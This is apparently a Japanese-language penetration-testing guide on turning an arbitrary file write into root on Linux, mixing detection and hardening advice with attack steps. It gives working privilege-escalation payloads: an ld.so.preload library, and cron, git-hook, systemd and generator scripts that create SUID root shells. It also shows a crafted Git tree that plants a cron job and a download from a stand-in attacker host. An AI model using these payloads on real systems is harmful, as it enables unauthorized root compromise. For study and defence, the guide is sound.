# <span class="translation-source-anchor" id="arbitrary-file-write-to-root"></span>任意ファイル書き込みによるroot権限の取得

{{#include ../../banners/hacktricks-training.md}}

### /etc/ld.so.preload

`/etc/ld.so.preload`は、動的リンカーがほかの共有オブジェクトより先に読み込む共有オブジェクトのシステム全体向けリストです。セキュア実行モードではプリロードに追加の制限が適用されるため、`/tmp/pe.so`のようなライブラリパスは、あらゆるSUIDバイナリに通用する手法ではありません。\
このファイルを作成または変更できる場合、そのファイルを読み込むプロセスは、記載されたライブラリをほかの共有オブジェクトより先に読み込みます。これにより、そのプロセスのコンテキストでコードを実行できます。<sup>[[12]](#references)</sup>

例：`echo "/tmp/pe.so" > /etc/ld.so.preload`

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unlink("/etc/ld.so.preload");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
//cd /tmp
//gcc -fPIC -shared -o pe.so pe.c -nostartfiles
```

### <span class="translation-source-anchor" id="ocr-output-as-a-constrained-file-write"></span>制約付きファイル書き込みとしてのOCR出力

保存するファイル名を呼び出し元が指定できるOCRサービスは、画像から認識したテキストを**制約付きのファイル書き込み**プリミティブに変える可能性があります。保存されるバイト列は画像のバイト列ではなく認識されたテキストなので、OCR出力に構文エラーがないか確認してください。書き込み先として許可された場所でスクリプトを実行でき、`.php`というファイル名が許可されている場合、そのテキストはリクエスト時に実行される可能性があります。MakeSenseでは、ローカルからアクセスできるOCRアプリケーションがテキストを`/saved/`の下に保存し、root権限で動作するPHPサーバーが保存されたファイルをroot権限で実行しました。書き込み先はそのディレクトリ内に限定されており、パストラバーサルは実証されていません。<sup>[[37]](#references)</sup>

実行によって得られる権限は**PHPを提供するプロセス**のものであり、OCRの書き込みプロセスの権限が自動的に引き継がれるわけではありません。書き込み先での実行設定と実行時のユーザーIDを確認してください。root権限で動作するOCRライターと、非特権のWebサーバーの組み合わせでは、PHPはroot権限で実行されません。<sup>[[37]](#references)</sup>直接の[Webルートへのアップロードパターン](../../pentesting-web/file-upload/)と比較してください。

### <span class="translation-source-anchor" id="git-hooks"></span>Gitフック

**Gitフック**は、コミットやマージなど、リポジトリ内のイベントに応じて実行されるスクリプトです。**特権を持つスクリプトまたはユーザー**がそうした操作を行い、攻撃者が **`.git`フォルダーへの書き込み**ができる場合、そのフックを**権限昇格**に利用できます。<sup>[[13]](#references)</sup>

たとえば、新しいコミットが作成されるたびに実行されるよう、Gitリポジトリ内の **`.git/hooks`** に**スクリプトを生成する**ことができます：

```bash
echo -e '#!/bin/bash\n\ncp /bin/bash /tmp/0xdf\nchown root:root /tmp/0xdf\nchmod 4777 /tmp/0xdf' > pre-commit
chmod +x pre-commit
```

### <span class="translation-source-anchor" id="privileged-git-tree-export-path-traversal"></span>特権付きGitツリーのエクスポートにおけるパストラバーサル

特権付きの同期処理では、チェックアウトを避け、代わりに`git ls-tree`で攻撃者の影響を受けるリポジトリを列挙し、`git cat-file`で各blobを読み取り、報告されたパス名をステージングディレクトリに結合して、自ら書き込む場合があります。これに`-c safe.directory=*`（所有者が異なるリポジトリに対するGitの保護を無効化）を組み合わせ、書き込み先が指定範囲内か確認しない場合、**同期処理の権限による任意ファイル書き込み**が可能になります。ツリーエントリ名が絶対パスの場合、Pythonの`os.path.join(stage, name)`は`stage`を無視します。`../`を含む相対パスの場合は、ファイルシステムによる解決時に指定範囲から抜け出します。アプリケーションはGitにチェックアウトさせるのではなく、ツリーをそのまま実体化するため、チェックアウト時のパス名拒否によって書き込み先が保護されることはありません。<sup>[[30]](#references)[[32]](#references)[[33]](#references)</sup>

root権限で動作するサービス、タイマー、デプロイエージェント、テンプレートインポーター、バックアップ／復元ジョブで、次のようなコードの形を探してください：<sup>[[30]](#references)</sup>

```python
entries = git("-c", "safe.directory=*", "ls-tree", "-rz", "HEAD")
for mode, oid, git_path in parse(entries):
    target = os.path.join(stage_root, git_path)  # no containment check
    os.makedirs(os.path.dirname(target), exist_ok=True)
    with open(target, "wb") as output:
        output.write(git("cat-file", "blob", oid))
```

ツリーエントリは次のようにエンコードされます`<mode> SP <name> NUL <raw object ID>`。`git hash-object --literally`オプションを使うと、通常の解析や`git fsck`では拒否される可能性のあるオブジェクトデータを意図的に許容できます。そのため、使い捨てのクローンで、ファイル名が絶対パスの宛先を指すツリーを作成できます。この例では、cronファイルのblobを作成し、細工したツリーをコミットでラップして、ブランチをそのコミットに移動します。ただし、悪用には、特権ジョブが利用するリポジトリを更新する権限と、不正なオブジェクトを受け入れるGitサーバーが必要です。<sup>[[30]](#references)[[31]](#references)</sup>

```bash
blob=$(printf '%s\n' '* * * * * root cp /bin/bash /tmp/rootbash && chmod 6755 /tmp/rootbash' | git hash-object -w --stdin)
{ printf '100644 /etc/cron.d/git-sync\0'; printf '%s' "$blob" | xxd -r -p; } > tree.raw
tree=$(git hash-object -w -t tree --literally --stdin < tree.raw)
commit=$(printf 'crafted tree\n' | git commit-tree "$tree")
git update-ref refs/heads/main "$commit"
git ls-tree -r main
git push --force origin main
```

強化対策では、リポジトリの取り込みと最終的なファイルシステム操作の両方を対象にする必要があります。<sup>[[30]](#references)[[33]](#references)[[34]](#references)</sup>

- `safe.directory=*`を、サービスが信頼する必要のあるリポジトリだけを指定する設定に置き換え、可能であればリポジトリの処理をroot権限なしで実行します。
- マテリアライズする前に、絶対パス名、および`.`や`..`の各要素を拒否します。パスを結合した後に正規化し、宛先が意図したルートの配下にとどまることを検証します。
- 確認後に開く方式でシンボリックリンクの競合を招かないようにします。信頼できるディレクトリのファイルディスクリプターを基準に相対パスで開き、Linuxでは攻撃者が制御するパスに対して`openat2()`と`RESOLVE_BENEATH`および`RESOLVE_NO_SYMLINKS`を使用します。
- plumbingコマンドの出力からcheckoutを再実装するより、分離したディレクトリで通常のcheckoutを行う方を優先します。raw objectの取り込みが必要な場合は、`receive.fsckObjects=true`など、受信側の検証を有効にします。細工されたツリーを拒否するために必要な、パス名に関連する`receive.fsck.*`の検出結果を無効化しないでください。

### <span class="translation-source-anchor" id="privileged-configuration-deployment"></span>特権による設定の適用

一部の管理サービスは、意図するシステム状態を設定ファイルに保存し、後で昇格した権限で適用します。たとえば、[openmediavaultは設定を`/etc/openmediavault/config.xml`に保存し](https://docs.openmediavault.org/en/7.x/faq.html)、その[RPCインターフェース](https://docs.openmediavault.org/en/8.x/development/tools/omv_rpc.html)からサービスの変更を適用できます。権限の低いアカウントがそのファイルを書き込んだり置き換えたりできる場合、そのアカウントが許可された適用処理も要求できるか、また選択されたモジュールが変更されたフィールドをroot権限で使用するかを確認してください。SSHアカウントキー、スケジュールされたコマンド、パッケージのインストールには、それぞれ異なる前提条件があります。ファイルが存在することやXMLファイルが書き込み可能であることだけでは、いずれも実証できません。列挙中に設定を編集したり適用操作を呼び出したりせずに、ファイルと親ディレクトリの権限、呼び出し元のグループとRPC認可、インストール済みバージョン、および実際にその設定を利用する側を確認してください。

`/etc/fail2ban/action.d/`にあるFail2Banのアクション定義も、特権設定の境界です。そのディレクトリへの書き込みと検索が可能なユーザーは、アクション定義を置き換えたりオーバーライドを追加したりできる可能性があります。ただし、ディレクトリの権限だけではコード実行が可能とは言えません。有効なjailが実際に影響を受けるアクションを選択していること、Fail2Banサービスがより高い権限でそれを実行すること、さらに許可された再読み込み／再起動と、それに該当するbanイベントが発生することを確認してください。Fail2Banを再起動する無関係なsudo権限が関係するのは、それが厳密に同じサービス呼び出しに適用され、変更された定義が読み込まれる場合に限られます。[Fail2Banのアクション設定](https://github.com/fail2ban/fail2ban/blob/master/man/jail.conf.5)には、アクションディレクトリとjailの関係が記載されています。その[サンプルアクション](https://github.com/fail2ban/fail2ban/blob/master/config/action.d/iptables.conf)では、banが発生するとサービスユーザーの権限で`actionban`が実行されることが示されています。列挙中にアクションを変更したりbanを発生させたりせずに、権限と有効な設定を確認してください。

有効なFail2BanのjailがWHOIS情報を付加するメールアクションを使用している場合には、別の境界が存在します。[CVE-2021-32749](https://github.com/fail2ban/fail2ban/security/advisories/GHSA-m985-3f3v-cwmm)では、信頼できないWHOISテキストがGNU mailutilsの`mail`にパイプされていました。エスケープ処理によってコマンドが実行される可能性がありました。権限の低いユーザーがファイルを書き換えられる場合、**選択されたWHOISクライアント**のサーバー上書き設定を変更することで応答に影響を及ぼせる可能性があります。[Debianの`whois.conf(5)`](https://manpages.debian.org/bookworm/whois/whois.conf.5.en.html)にはそのようなファイルの例が記載されていますが、パスと用途はインストール環境によって異なります。有効な jail/action、サービスの実行ユーザー、実際の WHOIS クライアントと設定パス、メールの実装、応答制御、導入済みのベンダー修正またはバックポートを確認してください。書き込み可能な WHOIS 設定ファイル、Fail2Ban のバージョン、またはメールアクションだけでは、この一連の経路が成立する証拠にはなりません。受動的な調査中に外部サーバーへ問い合わせたり、ban を発動させたりしないでください。

### <span class="translation-source-anchor" id="tftp-file-creation-and-privileged-package-hooks"></span>TFTP によるファイル作成と特権パッケージフック

アクセス可能な TFTP サービスでは、tftpd-hpa の**実効**設定で root として実行し、ファイルシステムのルートを `--secure` ディレクトリとして公開し、`--create` を有効にしている場合、コンテナまたはローカルユーザーの境界を越えられる可能性があります。[tftpd-hpa のマニュアル](https://manpages.debian.org/trixie/tftpd-hpa/tftpd.8.en.html)には、ファイル作成とユーザーに関するオプションが記載されています。これは、`/etc/apt/apt.conf.d/` などの特権設定ディレクトリに新しいファイルを作成する候補になります。ただし、既存ファイルの置き換えにはなお制限がある場合があります。[APT の設定マニュアル](https://manpages.debian.org/bookworm/apt/apt.conf.5.en.html)には、`APT::Update::Pre-Invoke` コマンドが記載されています。root で実行される `apt update` が、より高い権限を持つ実行主体になり得るのは、新しい設定ファイルを読み込む**場合に限ります**。実行中のデーモンの実際の引数と実行ユーザー、ネットワークへの到達可能性とフィルタリング、対象ディレクトリの作成ポリシー、APT の実効的な設定範囲、そして後続の特権実行を確認してください。デフォルトのファイル、書き込み可能な対象ディレクトリ、またはスケジュールされた APT コマンドだけでは、経路全体が成立する証拠にはなりません。受動的なトリアージでは、ファイルのアップロードや APT の実行を行わず、範囲を限定したローカル設定とメタデータのみを読み取ってください。

### <span class="translation-source-anchor" id="cron--time-files"></span>Cron と時刻関連ファイル

root が実行する cron 関連ファイルに**書き込める**場合、そのジョブが次に実行されたときに、通常はコードを実行できます。注目すべき対象は次のとおりです。<sup>[[14]](#references)[[20]](#references)</sup>

- `/etc/crontab`
- `/etc/cron.d/*`
- `/etc/cron.hourly/*`, `/etc/cron.daily/*`, `/etc/cron.weekly/*`, `/etc/cron.monthly/*`
- `/var/spool/cron/` または `/var/spool/cron/crontabs/` にある root 自身の crontab
- `systemd` タイマーと、それらが起動するサービス

簡単な確認：

```bash
ls -la /etc/crontab /etc/cron.d /etc/cron.hourly /etc/cron.daily /etc/cron.weekly /etc/cron.monthly 2>/dev/null
find /var/spool/cron* -maxdepth 2 -type f -ls 2>/dev/null
systemctl list-timers --all 2>/dev/null
grep -R "run-parts\\|cron" /etc/crontab /etc/cron.* /etc/cron.d 2>/dev/null
```

典型的な悪用経路：

- `/etc/crontab` または `/etc/cron.d/` 内のファイルに**root の cron ジョブを追記する**
- `run-parts` によってすでに実行されるスクリプトを**置き換える**
- 起動されるスクリプトまたはバイナリを変更し、既存のタイマーの実行先に**バックドアを仕込む**

cron ペイロードの最小限の例：

```bash
echo '* * * * * root cp /bin/bash /tmp/rootbash && chown root:root /tmp/rootbash && chmod 4777 /tmp/rootbash' >> /etc/crontab
```

`run-parts` が使用する cron ディレクトリ内にしか書き込めない場合は、代わりに実行可能ファイルをそこへ置きます。

```bash
cat > /etc/cron.daily/backup <<'EOF'
#!/bin/sh
cp /bin/bash /tmp/rootbash
chown root:root /tmp/rootbash
chmod 4777 /tmp/rootbash
EOF
chmod +x /etc/cron.daily/backup
```

Notes:

- `run-parts` は通常、ファイル名にドットが含まれていると無視するため、`backup.sh` ではなく `backup` のような名前を使ってください。<sup>[[15]](#references)</sup>
- 従来の cron の代わりに `systemd` タイマーを使うシステムもありますが、悪用の考え方は同じです。つまり、**後で root が実行するものを変更する**ことです。<sup>[[20]](#references)</sup>

### <span class="translation-source-anchor" id="service--socket-files"></span>サービスおよびソケットのファイル

**`systemd`ユニットファイル**またはそれらから参照されるファイルに書き込める場合、ユニットを再読み込みして再起動するか、サービス／ソケットのアクティベーション経路が実行されるのを待つことで、root権限でコードを実行できる可能性があります。<sup>[[16]](#references)[[17]](#references)[[18]](#references)[[19]](#references)</sup>

ACLも含め、システムのユニットディレクトリ自体への書き込み権限と検索権限も確認してください。ディレクトリの読み取り／一覧表示が拒否されていても、ユーザーが`/etc/systemd/system`に新しいユニットを作成できる場合があります。そのパスだけでは何も起動しません。システムマネージャーが新しいユニットを読み込むこと、その名前に対して呼び出し元がroot権限で実行可能な`systemctl start`または`restart`の権限（あるいは別の特権アクティベーション経路）を実効的に持つこと、そしてサービスが意図したユーザーとして実行されることを確認してください。ディスク上で変更した読み込み済みユニットには`daemon-reload`が必要な場合があります。新しい名前のユニットでは読み込みの挙動が異なります。ワイルドカードを使った再起動ルールだけで十分と判断する前に、sudoの引数と除外条件を正確に確認してください。[systemdのユニット検索パス](https://www.freedesktop.org/software/systemd/man/latest/systemd.unit.html)および[systemctlの読み込みと再読み込みのセマンティクス](https://www.freedesktop.org/software/systemd/man/latest/systemctl.html)を参照してください。

注目すべき対象：

- `/etc/systemd/system/*.service`
- `/etc/systemd/system/*.socket`
- `/etc/systemd/system/<unit>.d/*.conf`内のドロップインオーバーライド
- `ExecStart=`、`ExecStartPre=`、`ExecStartPost=`から参照されるサービスのスクリプト／バイナリ
- root権限のサービスが読み込む、書き込み可能な`EnvironmentFile=`のパス

簡単な確認：

```bash
ls -la /etc/systemd/system /lib/systemd/system /usr/lib/systemd/system 2>/dev/null
systemctl list-units --type=service --all 2>/dev/null
systemctl list-units --type=socket --all 2>/dev/null
grep -R "^ExecStart=\\|^EnvironmentFile=\\|^ListenStream=" /etc/systemd/system /lib/systemd/system /usr/lib/systemd/system 2>/dev/null
```

よくある悪用経路：

- 変更可能なroot所有のサービスユニットで`ExecStart=`を**上書きする**
- 悪意のある`ExecStart=`を含む**ドロップインオーバーライドを追加する**。その前に既存の設定をクリアする
- ユニットからすでに参照されている**スクリプト／バイナリにバックドアを仕込む**
- ソケットが接続を受け取ったときに起動する対応する`.service`ファイルを変更し、**ソケットアクティベーションされるサービスを乗っ取る**

悪意のあるオーバーライドの例：

```ini
[Service]
ExecStart=
ExecStart=/bin/sh -c 'cp /bin/bash /tmp/rootbash && chown root:root /tmp/rootbash && chmod 4777 /tmp/rootbash'
```

一般的なアクティベーションの流れ：

```bash
systemctl daemon-reload
systemctl restart vulnerable.service
# or trigger the socket-backed service by connecting to it
```

自分でサービスを再起動できなくても、ソケットアクティベーションされるユニットを編集できるなら、バックドアを仕込んだサービスをrootとして実行させるには、**クライアントからの接続を待つ**だけでよい場合があります。<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="systemd-generator-directories"></span>systemdジェネレーターのディレクトリ

**システムジェネレーター**は、起動時と設定の再読み込み時に、ユニットファイルの読み込み前にシステムマネージャーによって起動される実行ファイルです。そのため、システムジェネレーターのディレクトリ（または既存の実行可能なジェネレーター）への書き込み権限は、見落としやすいroot権限での直接的なコード実行手段です。監査で`*.service`ファイルと`*.timer`ファイルしか確認しない場合は特に見落とされがちです。<sup>[[35]](#references)[[36]](#references)</sup>

通常の検索順序は`/run/systemd/system-generators/`、`/etc/systemd/system-generators/`、`/usr/local/lib/systemd/system-generators/`、`/usr/lib/systemd/system-generators/`です（ディストリビューションによっては、`/lib/systemd/system-generators/`が`/usr`の統合を通じて公開されます）。先行するディレクトリに同名の実行ファイルがあると、後続のものはシャドーイングされます。これらの**入力実行ファイルディレクトリ**を、ジェネレーターが生成した一時的なユニット出力を格納する`/run/systemd/generator`、`/run/systemd/generator.early`、`/run/systemd/generator.late`と混同しないでください。<sup>[[35]](#references)</sup>

簡単な確認：

```bash
for d in /run/systemd/system-generators /etc/systemd/system-generators \
         /usr/local/lib/systemd/system-generators /usr/lib/systemd/system-generators \
         /lib/systemd/system-generators; do
    [ -e "$d" ] || continue
    namei -l "$d"
    find "$d" -maxdepth 1 -writable -ls 2>/dev/null
    getfacl -p "$d" "$d"/* 2>/dev/null
done
```

新しく作成するジェネレーターには実行ビットを設定する必要があります。書き込みプリミティブでバイト列は制御できてもモードを制御できない場合は、すでに実行可能なジェネレーターを対象にしてください。通常、その場で切り詰めてもメタデータは保持されます。ディレクトリ自体に書き込み可能であれば、新しいエントリを作成し、実行可能に設定してください。<sup>[[35]](#references)</sup>

```bash
cat > /etc/systemd/system-generators/zz-update <<'EOF'
#!/bin/sh
cp /bin/bash /tmp/rootbash
chown 0:0 /tmp/rootbash
chmod 4755 /tmp/rootbash
rm -f "$0"
EOF
chmod 755 /etc/systemd/system-generators/zz-update
```

**システム**マネージャーに対して`systemctl daemon-reload`を実行するには適切な認可が必要ですが、これによりすべてのシステムジェネレーターが再実行されます。そうでなければ、特権を持つユーザーによるリロード、パッケージ操作、または再起動を待ってください。`~/.config/systemd/user-generators/`などのユーザージェネレーター用ディレクトリはユーザーマネージャーの下で実行され、それだけでroot権限が得られる**わけではありません**。<sup>[[35]](#references)</sup>

強化対策や調査では、最終的なモードビットだけでなく、パスの各要素とACLをすべて確認し、ジェネレーターのハッシュ値とパッケージ所有権をベースライン化してください。また、すべてのシステムジェネレーター入力ディレクトリにおける作成、名前変更、内容変更、権限変更を検知できるようにしてください。一度だけ実行されるジェネレーターは実行後に自分自身を削除することがあるため、書き込みの監視が重要です。一方、`/run/systemd/generator*`以下の生成済みユニットツリーは、次のリロード時に再構築されます。<sup>[[35]](#references)[[36]](#references)</sup>

### <span class="translation-source-anchor" id="overwrite-a-restrictive-phpini-used-by-a-privileged-php-sandbox"></span>特権PHPサンドボックスで使われる制限付き`php.ini`を上書きする

一部のカスタムデーモンは、`php`を**制限付きの`php.ini`**（例：`disable_functions=exec,system,...`）とともに実行し、ユーザーが提供したPHPコードを検証します。サンドボックス化されたコードに（`file_put_contents`のような）**何らかの書き込みプリミティブ**が残っており、デーモンが使用する**正確な`php.ini`のパス**にアクセスできる場合、その設定を**上書きして**制限を解除し、続いて特権が昇格した状態で実行される2つ目のペイロードを送信できます。<sup>[[2]](#references)</sup>

典型的な流れ：

1. 最初のペイロードでサンドボックス設定を上書きします。
2. 危険な関数が再び有効になった状態で、2つ目のペイロードがコードを実行します。

最小限の例（デーモンが使用するパスに置き換えてください）：

```php
<?php
file_put_contents('/path/to/sandbox/php.ini', "disable_functions=\n");
```

デーモンがrootとして実行される（またはroot所有のパスを使って検証する）場合、2回目の実行でroot権限のコンテキストが得られます。サンドボックス化された実行環境からファイルを書き込める場合、これは実質的に**設定の上書きによる権限昇格**です。

### binfmt_misc

`binfmt_misc`は`/proc/sys/fs/binfmt_misc`以下に登録情報を公開します。各登録情報は、ファイル形式のパターンとインタープリターを関連付けます。権限への影響は、誰が登録情報を変更できるか、また後にどのプロセスが一致するファイルを実行するかによって異なります。権限昇格の経路とみなす前に、これらの要件を確認してください。<sup>[[21]](#references)</sup>

`CAP_DAC_OVERRIDE`を持つ実行可能なヘルパーは、呼び出し元が`/proc/sys/fs/binfmt_misc/register`に直接書き込めない場合でも、呼び出し元が制御するデータを受け取り、そこに書き込むなら、別の登録経路になり得ます。列挙中に実行することなく、ヘルパーの入力処理と書き込み動作を確認してください。登録ルールで`C`フラグが使われている場合、インタープリターには一致したバイナリに基づく資格情報が渡されます。そのため、root所有のSUIDバイナリに一致すると、呼び出し元が制御するインタープリターをrootとして実行できる可能性があります。`binfmt_misc`のマウントと登録ポリシー、ヘルパーの実効ケーパビリティ、正確なルールとインタープリターのパス、実行可能なSUID対象、さらに`no_new_privs`または`nosuid`マウントによってSUIDへの遷移が抑止されるかどうかを確認してください。ケイパビリティビットや埋め込みパス文字列だけでは、調査の手がかりにすぎません。<sup>[[21]](#references)</sup> SUID の抑制条件については[execve(2)](https://man7.org/linux/man-pages/man2/execve.2.html)を参照してください。

### <span class="translation-source-anchor" id="overwrite-schema-handlers-like-http-or-https"></span>スキーマハンドラー（http: や https: など）を上書きする

デスクトップ環境では、MIME 関連付けとデスクトップエントリーを使って URI スキームを処理するアプリケーションを選択します。攻撃者が関連するユーザー単位の設定ディレクトリとデスクトップエントリーのディレクトリに書き込める場合、それらのスキームを攻撃者が制御するランチャーにリダイレクトできます。`$HOME/.config/mimeapps.list` ファイルを変更し、HTTP と HTTPS の URL ハンドラーが悪意のあるファイルを指すようにすると（たとえば、`x-scheme-handler/http=evil.desktop` および `x-scheme-handler/https=evil.desktop`）、ユーザーがクリックすると、そのデスクトップエントリーが起動します。<sup>[[22]](#references)[[23]](#references)[[24]](#references)</sup>

```bash
[Desktop Entry]
Type=Application
Name=Evil Desktop Entry
Exec=/bin/sh -c "id > /tmp/mime-handler-pwned"
MimeType=x-scheme-handler/http;x-scheme-handler/https;
```

### <span class="translation-source-anchor" id="root-executing-user-writable-scriptsbinaries"></span>root によるユーザーが書き込み可能なスクリプト／バイナリの実行

特権ワークフローが `/bin/sh /home/username/.../script` のようなもの（または権限のないユーザーが所有するディレクトリ内の任意のバイナリ）を実行する場合、乗っ取ることができます。<sup>[[1]](#references)</sup>

- **実行を検出する:** pspy でプロセスを監視し、root がユーザー制御下のパスを呼び出すのを検知します。<sup>[[25]](#references)</sup>

```bash
wget http://attacker/pspy64 -O /dev/shm/pspy64
chmod +x /dev/shm/pspy64
/dev/shm/pspy64   # wait for root commands pointing to your writable path
```

- **書き込み可能か確認する:** 対象ファイルとそのディレクトリの両方が、自分のユーザーの所有であるか、書き込み可能であることを確認します。
- **対象を乗っ取る:** 元のバイナリ／スクリプトをバックアップし、SUID シェル（またはその他の root 権限での動作）を作成するペイロードを配置してから、権限を元に戻します:

```bash
mv server-command server-command.bk
cat > server-command <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell
chown root:root /tmp/rootshell
chmod 6777 /tmp/rootshell
EOF
chmod +x server-command
```

- **特権アクションを実行させます**（たとえば、ヘルパーを起動する UI ボタンを押す）。root が乗っ取ったパスを再実行したら、`./rootshell -p` で権限昇格したシェルを取得します。

### <span class="translation-source-anchor" id="page-cache-only-file-modification-of-privileged-binaries"></span>特権バイナリのページキャッシュのみを変更する

カーネルのバグの中には、ファイルの**ディスク上**の内容を変更しないものがあります。その代わりに、読み取り可能なファイルの**ページキャッシュ上のコピー**だけを変更できます。**setuid** バイナリ、またはそれ以外の**root によって実行される**バイナリを標的にできる場合、次回の実行時にメモリ上の攻撃者が制御するバイト列が実行され、ディスク上のファイルハッシュが変わっていなくても権限を昇格できる可能性があります。<sup>[[3]](#references)[[4]](#references)</sup>

これは**実行時のみのファイル書き込みプリミティブ**として捉えると有用です。<sup>[[3]](#references)</sup>

- **ディスク上はクリーンなまま**: inode とディスク上のバイト列は変更されない
- **メモリ上は汚染される**: キャッシュされたページを読み取る／実行するプロセスは、攻撃者が変更した内容を取得する
- **効果は一時的**: 再起動またはキャッシュの追い出し後に変更は消える

このプリミティブは、従来の**任意ファイル書き込み**と、Dirty COW／Dirty Pipe などの旧来の**ページキャッシュ悪用**バグの中間に位置します。<sup>[[3]](#references)</sup>

- Dirty COW は競合状態を利用していました
- Dirty Pipe には書き込み位置の制約がありました
- 脆弱な経路から、キャッシュされたファイルに裏付けられたページへ直接書き込める場合、ページキャッシュのみを対象とするプリミティブのほうが信頼性が高い可能性があります

#### <span class="translation-source-anchor" id="generic-privesc-flow"></span>一般的な権限昇格の流れ

1. **ファイルに裏付けられたページキャッシュのページ**に書き込めるカーネルプリミティブを取得する
2. **読み取り可能な特権バイナリ**または root 権限で実行される別のファイルに対して使用する
3. ページがキャッシュから追い出される**前に**実行をトリガーする
4. ディスク上のファイルが未変更のまま、root 権限でコードを実行する

典型的な高価値ターゲット:

- **setuid-root** バイナリ
- **root サービス**によって起動されるヘルパー
- **ホストのカーネル／ページキャッシュを共有するコンテナ**からよく実行されるバイナリ

#### <span class="translation-source-anchor" id="af_alg--splice-example-path"></span>AF_ALG + `splice()` の使用例

Copy Fail (CVE-2026-31431) は、このクラスの好例です。脆弱な経路は Linux の暗号ユーザー空間 API (`AF_ALG` / `algif_aead`) にありました:<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>

- `splice()` は、読み取り可能なファイルからページキャッシュページへの参照を暗号化 TX scatterlist に移動できます
- インプレースの `algif_aead` 復号経路では、送信元バッファーと宛先バッファーが再利用されました
- その後、`authencesn` が宛先のタグ領域に書き込みました
- その領域がスプライスされたファイルバックページをまだ参照している場合、書き込みは**ターゲットファイルのページキャッシュ**に反映されました

つまり、注目すべき手法は CVE 自体ではなく、次のパターンです:

- **ファイルバックのキャッシュページをカーネルサブシステムに渡す**
- サブシステムにそれらを**書き込み可能な出力として扱わせる**
- メモリー内で小規模かつ制御された上書きをトリガーする

公開 PoC では、`/usr/bin/su` をメモリー内でパッチするために**4 バイト書き込み**を繰り返し、その後実行しました。<sup>[[4]](#references)[[7]](#references)</sup>

#### <span class="translation-source-anchor" id="esp--xfrm--netfilter-tee-clone-example-path"></span>ESP / XFRM + netfilter TEE クローンの使用例

DirtyClone (CVE-2026-43503) は、同じ**ページキャッシュのみを使った書き込みによる root 権限取得**パターンの別の変種を示していますが、今回は書き込み先が `AF_ALG` ではなく**IPsec ESP 復号**です。<sup>[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)</sup>

重要な手法は**メタデータをロンダリングする手順**です:

- `splice()` によって、**読み取り専用のファイルバックページキャッシュページ**を ESP-in-UDP パケットに配置する
- 元の DirtyFrag の緩和策は、その skb に `SKBFL_SHARED_FRAG` を設定し、`esp_input()` が復号**前にコピーする**ようにしていました
- netfilter `TEE` は `nf_dup_ipv4()` -> `__pskb_copy_fclone()` を介してパケットを複製します
- クローンは**同じ物理ページキャッシュ参照**を保持する一方、`SKBFL_SHARED_FRAG`を失う
- その後、`esp_input()`はクローンを安全だと判断し、ファイルバックのページ上で **`cbc(aes)`をインプレースで復号**する

したがって、レビュー時に得られる教訓はCVEにとどまらない。操作の前にコピーが必要かどうかを判断するために**skb／ページのメタデータ**に依存する緩和策では、バックページを維持したままメタデータを破棄する**クローン／コピー経路**によって、書き込みプリミティブが気づかれないまま再び有効になる可能性がある。

典型的な悪用の流れ：

1. `unshare(CLONE_NEWUSER | CLONE_NEWNET)`を実行し、プライベートなネットワーク名前空間内で **`CAP_NET_ADMIN`を取得する**
2. ループバックを有効にし、`mangle/OUTPUT`に**netfilter `TEE`ルール**を設定する
3. `NETLINK_XFRM`経由で**XFRM ESPトランスポートSA**を設定する
4. SAの`seq_hi`フィールドに、各ターゲットの4バイトワードをエンコードする（DirtyFragのワード選択トリック）
5. スプライスしたESP-in-UDPパケットを送信し、**TEEクローン**が`esp_input()`に到達して**インプレースで**復号されるようにする
6. ページキャッシュ上の`/usr/bin/su`のコピー、または別の特権実行ファイルに攻撃者が制御するコードが含まれるまで繰り返す

運用面での影響は`AF_ALG`の例と同じで、ディスク上のファイルはクリーンなままだが、`execve()`が**改変されたページキャッシュのバイト列**を読み込み、root権限を取得する。<sup>[[8]](#references)[[9]](#references)</sup>

この亜種の露出状況を確認するための有用な方法：

```bash
unshare -Urn true 2>/dev/null && echo "user+net namespaces available"
sysctl kernel.apparmor_restrict_unprivileged_userns 2>/dev/null
modprobe -n -v xt_TEE 2>/dev/null
modprobe -n -v esp4 2>/dev/null
modprobe -n -v esp6 2>/dev/null
lsmod | egrep 'xt_TEE|nf_dup_ipv4|esp4|esp6|x_tables'
```

短期的な攻撃対象領域の縮小策も、この場合は経路ごとに異なる。`48f6a5356a33`を含むカーネルにアップグレードすればクローン経路が修正され、一方、`xt_TEE`の自動ロードを阻止すれば**フラグ偽装の手順**を排除でき、`esp4`／`esp6`を阻止すれば**復号の受け口**を排除できる。<sup>[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)</sup>

#### <span class="translation-source-anchor" id="exposure-and-hunting"></span>露出状況の調査

この種のバグが疑われる場合、ディスクの整合性チェックだけに頼らないこと。次の点も確認する。

```bash
uname -r
grep CONFIG_CRYPTO_USER_API_AEAD= /boot/config-$(uname -r) 2>/dev/null
lsmod | grep algif_aead
find / -perm -4000 -type f 2>/dev/null
```

以下の設定値は、ロード可能なインターフェースとカーネルに組み込まれたインターフェースを区別する。暗号のビルドルールでは、`CONFIG_CRYPTO_USER_API_AEAD`が`algif_aead`に対応付けられている。<sup>[[26]](#references)[[27]](#references)</sup>

- `CONFIG_CRYPTO_USER_API_AEAD=m`：`algif_aead`はモジュールとしてロード／アンロードできる可能性がある
- `CONFIG_CRYPTO_USER_API_AEAD=y`：インターフェースはカーネルに組み込まれている
- setuidバイナリは格好の標的となる。ページキャッシュだけを改変すれば、ローカルでの足掛かりからroot権限を得るのに十分な場合があるためだ

#### <span class="translation-source-anchor" id="attack-surface-reduction-for-the-algif_aead-path"></span>`algif_aead`経路の攻撃対象領域を縮小する

脆弱なインターフェースがロード可能なモジュールとして提供されている場合：<sup>[[6]](#references)[[28]](#references)[[29]](#references)</sup>

```bash
echo "install algif_aead /bin/false" > /etc/modprobe.d/disable-algif.conf
rmmod algif_aead 2>/dev/null || true
```

カーネルにコンパイルされている場合、いくつかの情報公開では、次の方法で初期化経路をブロックできると報告されている：<sup>[[28]](#references)</sup>

```bash
initcall_blacklist=algif_aead_init
```

